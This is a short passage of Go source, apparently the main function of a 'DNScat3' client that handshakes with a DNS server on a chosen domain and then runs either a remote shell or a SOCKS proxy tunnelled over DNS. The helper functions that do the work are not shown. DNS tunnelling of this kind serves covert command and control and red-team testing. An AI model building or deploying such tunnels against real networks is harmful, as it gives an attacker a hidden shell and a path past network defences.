		fmt.Fprintf(os.Stderr, "error: domain '%s' is %d chars — DNScat3 requires ≤ 10 chars (e.g. 1337.codes, t.nl)\n", d, len(d))
		os.Exit(1)
	}

	log.SetFlags(log.Ltime)
	log.Printf("DNScat3 Go client  domain=%s  dns=%s:%d  mode=%s",
		*domain, *dnsServer, *dnsPort, *mode)

	c, err := newClient(*domain, *dnsServer, *dnsPort)
	if err != nil {
		log.Fatal("init:", err)
	}

	log.Println("sending HELLO…")
	if err := c.handshake(); err != nil {
		log.Fatal("handshake:", err)
	}
	log.Println("session established")

	switch *mode {
	case "shell":
		if err := c.runShell(); err != nil {
			log.Fatal("shell:", err)
		}
	case "socks":
		if err := c.runSocks(*socksPort); err != nil {
			log.Fatal("socks:", err)
		}
	default:
		log.Fatalf("unknown mode: %s", *mode)
	}
}
